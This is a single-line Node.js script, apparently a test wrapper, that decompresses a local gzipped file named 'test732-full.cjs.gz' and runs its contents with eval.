const fs=require('fs'),zlib=require('zlib');const b=zlib.gunzipSync(fs.readFileSync('test732-full.cjs.gz')).toString();eval(b);
